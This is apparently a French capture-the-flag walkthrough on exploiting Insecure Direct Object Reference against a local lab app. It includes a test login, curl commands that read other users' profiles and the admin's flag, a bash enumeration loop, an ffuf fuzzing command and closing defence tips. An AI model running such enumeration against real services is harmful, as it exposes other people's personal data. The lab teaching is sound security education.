# Insecure Direct Object Reference (IDOR)

Challenge cible : **http://localhost:5006/** (Réseau Pro). Compte de test : `alice / alicepass123`.

## Comment ça marche

L'application identifie les objets (profils, factures, commandes...) par un identifiant simple (souvent un nombre) passé dans l'URL ou l'API, et vérifie seulement que **tu es connecté**, jamais que l'objet demandé **t'appartient**. Il suffit de changer l'id pour voir les données de quelqu'un d'autre.

## 1. Se connecter et observer son propre appel

```bash
curl -s -c cookies.txt http://localhost:5006/ -d "username=alice" -d "password=alicepass123"
curl -s -b cookies.txt http://localhost:5006/api/user/2/profile
```

Alice a l'id `2`. Note que la réponse contient ses infos.

## 2. Changer l'id — IDOR

```bash
curl -s -b cookies.txt http://localhost:5006/api/user/1337/profile
curl -s -b cookies.txt http://localhost:5006/api/user/3/profile
```

Le serveur renvoie le profil demandé sans vérifier qu'il correspond à la session connectée → le profil admin (id=1337) sort, flag inclus.

## 3. Énumérer systématiquement

```bash
for i in $(seq 1 1500); do
  curl -s -b cookies.txt "http://localhost:5006/api/user/$i/profile" \
    | grep -q '"error"' || echo "id $i : accessible"
done
```

## 4. Où chercher des IDOR en général

- URLs : `/invoice?id=1042`, `/order/8831`, `/document/report-2024-03.pdf`
- API REST : `/api/users/<id>`, `/api/orders/<id>/items`
- Paramètres cachés dans des formulaires (`<input type="hidden" name="user_id" value="2">`)
- Export/téléchargement de fichiers par id séquentiel
- WebSocket / GraphQL : mêmes principes, souvent moins testés donc moins protégés

## 5. Identifiants non séquentiels (UUID) — pas une protection totale

Un UUID empêche l'énumération par force brute, mais si l'UUID d'un autre utilisateur **fuite** ailleurs (dans un email, une URL partagée, un autre endpoint qui le révèle), le même défaut de contrôle d'accès reste exploitable. L'IDOR, c'est l'absence de vérification d'autorisation, pas la prévisibilité de l'id.

## 6. Outils

```bash
# Autorize (extension Burp) : rejoue chaque requête avec une session différente
# pour détecter automatiquement les manques de contrôle d'accès.

# Avec ffuf, fuzzer une plage d'ids :
ffuf -u "http://localhost:5006/api/user/FUZZ/profile" -w <(seq 1 2000) -b "session=TON_COOKIE"
```

## À retenir pour se défendre

- Chaque accès à un objet doit vérifier : **cet utilisateur a-t-il le droit sur CET id précis ?** (pas juste "est-il connecté").
- Centraliser cette vérification (décorateur / middleware), ne jamais la refaire à la main à chaque route.
- Logger et alerter sur les accès refusés répétés (signe d'énumération).
